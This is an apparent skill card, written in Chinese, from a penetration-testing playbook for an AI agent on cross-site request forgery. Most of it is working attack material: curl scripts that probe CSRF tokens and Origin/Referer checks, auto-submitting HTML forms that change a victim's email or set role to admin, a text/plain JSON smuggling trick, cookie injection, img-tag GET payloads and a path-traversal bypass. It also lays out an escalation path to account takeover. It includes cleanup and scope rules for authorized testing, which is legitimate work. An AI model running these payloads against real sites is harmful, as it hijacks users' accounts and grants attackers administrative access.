---
name: csrf
aliases: ["改密码接口有没有csrf", "去掉token还能不能用", "Cookie没SameSite能不能打", "加管理员能不能跨站发"]
description: >-
  跨站请求伪造工序卡。触发：改密/改邮箱/加管理员/转账/绑卡一类状态变更接口只靠 Cookie 鉴权；
  请求里有 `csrf_token`/`X-CSRF-Token`/`_token`/`authenticity_token` 但去掉它服务端照样处理；
  `Set-Cookie` 缺 `SameSite` 或明确 `SameSite=None; Secure`；接口收 `text/plain`、
  `application/x-www-form-urlencoded`、`multipart/form-data` 三种「简单请求」；
  JSON 接口在 `Content-Type` 不校验的情况下仍解析 body。
  产出：一个能自动提交的攻击页 + 状态真的变了的读回证据（不是 200）。
group: http
chain_stage: ② 互联网资产权限·跨站请求
absorbed:
  - csrf-exploitation
  - csrf-methodology
  - csrf-testing
  - hunt-csrf
  - spring-security-csrf-bypass
  - php-csrf-audit
version: 1.0.0
---

# CSRF（状态变更的跨站伪造）

## 一、触发信号

- 敏感动作接口：`/api/user/email`、`/api/account/password`、`/api/admin/add`、`/api/transfer`、`/api/card/bind`、`/api/mfa/disable`。
- 鉴权只靠 Cookie（无 `Authorization`），且响应不依赖 `Origin`/`Referer`。
- 请求里带 token（`csrf_token`、`_token`、`X-CSRF-Token`、`X-XSRF-TOKEN`、`authenticity_token`），但去掉/乱填仍回 200 或业务成功。
- `Set-Cookie:` 里没有 `SameSite`（Chrome 默认 Lax），或显式 `SameSite=None; Secure`。
- 接口接受 `Content-Type: text/plain` 且仍把 body 解析成表单/JSON（这是跨站能发的前提：简单请求不触发预检）。
- 前端有 `X-Requested-With: XMLHttpRequest` 检查，但这个头可以被表单以外的方式伪造。
- Spring Security / PHP 框架的 token 只在部分路径生效（`/api/**` 漏配）。

## 二、判据（四档）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `csrf-confirmed` | 三条同时成立：① 从 `https://<COLLAB>` 页面用纯 HTML 表单（**零 token、零 JS、零同源脚本**）提交；② 服务端**状态真的变了**；③ 用第三方客户端（另一浏览器/curl/管理列表）读回确认（新邮箱生效 / 新管理员出现在列表 / 新密码能登录）。三条齐 | 请求原文、表单 HTML、读回接口响应、变更前后对照 |
| `csrf-unverified` | 无 token 请求回 200 且 body 像成功，但读回状态没变（幂等、进队列、异步失败） | 为什么读回没变 |
| `csrf-hint` | 缺 token 但同站能成、跨站被 `SameSite=Strict` 或严格 `Origin` 挡；或只有 GET 型接口可疑 | 挡在哪一环 |
| `false-positive` | 去掉 token 后 200 实际是「token 无效」信封；接口幂等（`/logout` 类）；`Sec-Fetch-Site` 校验使浏览器不过而 curl 过；跨站请求因 `SameSite=Lax` 根本没带 Cookie（服务端看到的是匿名 → 401，被误读成"防护生效"） | 排除原因（写明是哪一条） |

**硬门槛**：200 不算。必须有**状态变更 + 独立读回**。读回要用不同客户端，别用发起 CSRF 的那个会话自证。

## 三、命令

### 3.1 Token 有效性阶梯（先证「服务端到底校不校」）

```bash
export T=<TARGET>; export CK="<COOKIE>"; export EP=/api/user/email; export RT=<COLLAB>
req () { curl -sS -o /tmp/r.b -w '%{http_code} ' -X POST "https://$T$EP" -H "Cookie: $CK" \
  -H "Content-Type: application/x-www-form-urlencoded" --data "$1"; head -c 160 /tmp/r.b; echo; }
echo -n "no-token      "; req "email=csrf$(openssl rand -hex 3)@$RT"
echo -n "empty-token   "; req "email=csrf$(openssl rand -hex 3)@$RT&csrf_token="
echo -n "random-token  "; req "email=csrf$(openssl rand -hex 3)@$RT&csrf_token=$(openssl rand -hex 16)"
echo -n "prefix-only   "; req "email=csrf$(openssl rand -hex 3)@$RT&csrf_token=csrf_abc"
echo -n "other-user    "; req "email=csrf$(openssl rand -hex 3)@$RT&csrf_token=<OTHER_ACCOUNT_TOKEN>"
echo -n "get-method    "; curl -sS -o /tmp/g.b -w '%{http_code}\n' -H "Cookie: $CK" "https://$T$EP?email=csrf$(openssl rand -hex 3)@$RT"
```

读法：`no-token` 与正常请求的业务体一致 → token 形同虚设；`other-user` 也成 → token 只校验格式/存在性、不绑会话。

### 3.2 SameSite 判读（这决定跨站能不能带 Cookie）

```bash
export T=<TARGET>
curl -sS -D- -o /dev/null "https://$T/" | grep -i '^set-cookie' | tr -d '\r'
# 关注：SameSite=None（可跨站） / 缺省（Chrome=Lax） / Lax / Strict；有没有 Secure、HttpOnly、__Host- 前缀
```

判据：`SameSite=None; Secure` → 跨站 form POST 会带 Cookie，传统 CSRF 可用；缺省或 Lax → 跨站 **POST 表单不带** Cookie，只能打 GET 型或顶层导航型。

### 3.3 经典表单 PoC（零 JS，最可靠）

```html
<!doctype html><meta charset="utf-8"><body onload="document.forms[0].submit()">
<form action="https://<TARGET>/api/user/email" method="POST">
  <input type="hidden" name="email" value="attacker@<COLLAB>">
  <input type="hidden" name="csrf_token" value="anything">
</form>
```

### 3.4 JSON 接口用 `text/plain` 表单打（绕过预检）

`enctype="text/plain"` 把 `name=value` 原样拼成 body，正好构造出 JSON：

```html
<body onload="document.forms[0].submit()">
<form action="https://<TARGET>/api/user/update" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@<COLLAB>","role":"admin","pad":"' value='"}'>
</form>
```

实际 body：`{"email":"attacker@<COLLAB>","role":"admin","pad":"="}`（`=` 落在 `pad` 值里）。服务端宽松解析 JSON 即成立；多字段变体把 `pad` 换成任意可忽略字段。

### 3.5 `multipart` 变体（有些框架只解析 multipart）

```html
<form action="https://<TARGET>/api/upload-avatar" method="POST" enctype="multipart/form-data">
  <input type="hidden" name="email" value="attacker@<COLLAB>">
</form>
```

### 3.6 Origin / Referer 校验绕过（逐条试，一次只改一个）

```bash
export T=<TARGET>; export CK="<COOKIE>"
try () { printf '%-26s ' "$1"; shift; curl -sS -o /tmp/o.b -w '%{http_code} ' -H "Cookie: $CK" "$@" \
  -X POST "https://$T/api/user/email" --data "email=csrf$(openssl rand -hex 3)@<COLLAB>"; head -c 120 /tmp/o.b; echo; }
try no-referer       -H "Referer:" -H "Origin:"
try origin-null      -H "Origin: null"
try referer-prefix   -H "Referer: https://<COLLAB>/https://$T/"
try referer-sub      -H "Referer: https://$T.<COLLAB>/"
try referer-query    -H "Referer: https://<COLLAB>/?$T"
try origin-subdomain -H "Origin: https://x.$T"
try method-override  -H "X-HTTP-Method-Override: POST" -X GET --data "email=csrf$(openssl rand -hex 3)@<COLLAB>"
```

### 3.7 双层提交 Cookie 绕过（需要能设 Cookie 的相邻域或 XSS）

```js
// 条件：服务端用「Cookie 值 == 参数值」校验，且 Cookie 可从子域写入
document.cookie = "csrf_token=attacker_value; domain=.<TARGET_ROOT>; path=/; secure";
fetch("https://<TARGET>/api/action", {method: "POST", credentials: "include",
  body: new URLSearchParams({csrf_token: "attacker_value"})});
```

### 3.8 真实读回（判据只认这一步）

```bash
# 改邮箱后：另一客户端读账号信息，确认真的变了
curl -sS -H "Cookie: <OTHER_SESSION_OR_RELOGIN_COOKIE>" "https://<TARGET>/api/user/info" | head -c 300
# 加管理员后：管理列表确认新账号出现
curl -sS -H "Cookie: <COOKIE>" "https://<TARGET>/api/admin/user/list?page=1&size=5" | head -c 400
# 改密后：直接登录验证
curl -sS -o /dev/null -w 'login:%{http_code}\n' -X POST "https://<TARGET>/api/login" -H "Content-Type: application/json" --data '{"username":"<USER>","password":"<NEWPASS>"}'
```

### 3.9 浏览器端复现（把 PoC 真跑一遍）

```bash
python3 -m http.server 8080 --directory ./poc     # 用 browser-automation / kimi-webbridge 打开 http://<VPS>:8080/csrf.html
# 受害者已在另一标签登录目标站；观察 Network 里目标站请求是否 200 且带 Cookie，随后跑 §3.8 读回
```

### 补充：hunt-csrf 的可执行细节

**先用原始 HTTP 客户端试，别急着搭页面**：多数「防 CSRF」只是字符串比对 `Origin`/`Referer`，curl 一发就能判；只有确认能过再去做真跨源页。

```bash
curl -sS -o /dev/null -w '%{http_code}\n' -X POST "https://<TARGET>/profile" \
  -H 'Content-Type: application/x-www-form-urlencoded' -H "Origin: https://a-trusted.example" \
  -H "Cookie: <SESSION>" --data 'username=csrf_poc'
```

**token 的四种失败形态（每种都单独打一发）**：① **完全省略** token 字段（有些框架只在字段存在时才校验）；② 填空值；③ 填**格式正确但伪造**的值（按长度/正则校验的典型缺口）；④ 拿 **A 会话的 token 配 B 会话**（不绑会话）。

**SameSite=Lax 不等于安全，两条实际绕过**：① 顶层导航型 GET（或 redirect 链把 POST 转成 GET）；② **同父域兄弟子域发起**（`site` 而非 `origin` 判定 → Cookie 照带，Argo CD CVE-2024-22424 就是这个形态）。

**GET 型 CSRF 的真实武器是 `<img>` / `<script>`**，连表单都不用：

```html
<img src="https://<TARGET>/api/graphql?query=mutation{createSnippet(input:{title:%22x%22,visibilityLevel:public,content:%22pwn%22}){snippet{id}}}">
```

**路径穿越绕 token 校验**（按路径前缀豁免的实现，GitHub Enterprise CVE-2022-23732 类）：

```html
<form method=POST action="https://<TARGET>/setup/api/start/..%2f..%2fadmin%2fusers"><input name=login value=attacker></form>
```

**`X-CSRF: 1` 这类静态头（Duende BFF 及同类 ASP.NET BFF）**：头值所有调用者相同、**不绑用户**，作用只是强制跨源走预检 ⇒ 同源（含任何同父域子站）跨角色重放照样通过；`/negotiate` 之类 SignalR 端点常被排除在校验之外；一旦 `Cookie.Domain=".example.com"` 覆盖默认 host-only（丢掉 `__Host-` 前缀保护），**子域接管 = 直接 session fixation**：在接管域回 `Set-Cookie: .AspNetCore.Cookies=<攻击者会话>; Domain=.example.com`，受害者在 `app.example.com` 就带着攻击者会话。

**弱匹配值与其绕过**：`target.com.evil.com` 能过朴素的 `contains/endsWith` 判断；`Origin: null`（sandbox iframe）能过「只判有没有 Origin」的实现。SAML 面的 `RelayState`、OAuth 的 `state` 缺失同属本家族，但完整链路归 `oauth-saml-sso`。

**框架版本面（顺手一查）**：Grafana `/api/health` 取 `.version`，`< 8.3.5 / < 8.4.3 / < 7.5.15` 命中 CVE-2022-21703；监控类子域（Grafana/Prow/Prometheus）常在主站加固之外，`/monitoring/*`、`/api/v*/heartbeat`、`/api/v*/collect` 是高频 CSRF 面。

**范围纪律**：登录表单（没有既有会话可劫）、登出、只读 GET 都不进报告；`RelayState`/`state` 这类参数的判定要与「到底丢了什么」绑定——「token 缺失」不是影响，「能把攻击者 Oculus 账号绑到受害者 Facebook」才是影响。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 改邮箱/改手机 CSRF 成功 | 走找回流程接管账号 | `account-takeover-chain`、`password-reset-ato` |
| 加管理员 CSRF 成功 | 直接进后台 | `admin-console-postauth`、`bfla-vertical` |
| 改密 CSRF 成功 | 接管 + 维持 | `account-takeover-chain` |
| token 不绑会话（跨用户） | 结合 token 泄露面放大 | `session-token-lifecycle` |
| 只有 GET 型 CSRF | 找同站可嵌页面提升成功率 | `xss-to-admin` |
| 有 `SameSite=Bypass` 需求 | 找同站/子域 XSS 做同站请求 | `xss-to-admin` |

## 五、常见假阴性（这几条最容易判成"没有 CSRF"）

1. **只测 HTML 端点，没测 JSON 接口**：SPA 的主要状态变更都在 JSON 接口上，`text/plain` 表单就能打。
2. **用 curl 判 `SameSite`**：curl 永远带 Cookie，跨站限制只在浏览器里生效。判据必须看 `Set-Cookie` 的实际属性 + 浏览器实测。
3. **在无痕窗口里没登录就测**：匿名请求 401，被误读成「防护到位」。先确认 Cookie 有效（打一个已知需要登录的接口）。
4. **只测 `Origin` 不测「去掉 Origin」**：很多实现是「有 Origin 就校验，没 Origin 就放过」，浏览器 `form` 提交会带 Origin，但某些场景不带。
5. **curl 的 `-d` 自动加 `Content-Type: x-www-form-urlencoded`**，而浏览器表单可能是 `multipart`，服务端走不同解析分支。两种都要跑。
6. **token 校验被 `Referer` 兜住了**：看起来「无 token 也能过」，其实服务端在查 Referer 同源。把 Referer 去掉再测一次。
7. **接口支持 `_method=POST` 或 `X-HTTP-Method-Override`**：GET 型 CSRF 在这条路上能成，只测 POST 会漏。
8. **浏览器差异**：Chrome 的 Lax-by-default 与 Firefox/Safari 行为不同。判据用目标用户的主流浏览器，别用自己顺手的那一个。

## 六、清理与留痕

- 改过的状态**全部改回**：邮箱、手机、密码、绑卡、管理员账号（删掉自己加的），记录原值与改回时间；改过密码的要通知客户，不能改回的写进交接单并标注影响。
- PoC 页面（`poc/csrf.html`）留在本地卷宗，托管页测完下线；加过管理员账号的，确认删除后打一次列表接口验证（贴回显）。
- 报告字段：接口 / 缺失的防护（token/SameSite/Origin）/ PoC 文件名 / 状态变更前后读回证据；并明确写清「跨站是否带 Cookie」，这是本卡最常见的含混点。

## 七、与相邻卡的分工

- `cors-postmessage`：CORS 是「能不能读响应」，CSRF 是「能不能触发写」。两张卡互不复用判据。
- `xss-to-admin`：同站 XSS 能绕过 `SameSite`，但获取后台会话归那张。
- `session-token-lifecycle`：session 固定、token 绑定问题归那张；本卡只判「跨站能否驱动」。
- `oauth-saml-sso`：OAuth 的 `state` 缺失属于 CSRF 家族，但完整链路归 SSO 卡。
- `mass-assignment-role`：CSRF 提交里夹带 `role=admin` 时，参数绑定的判定归那张。
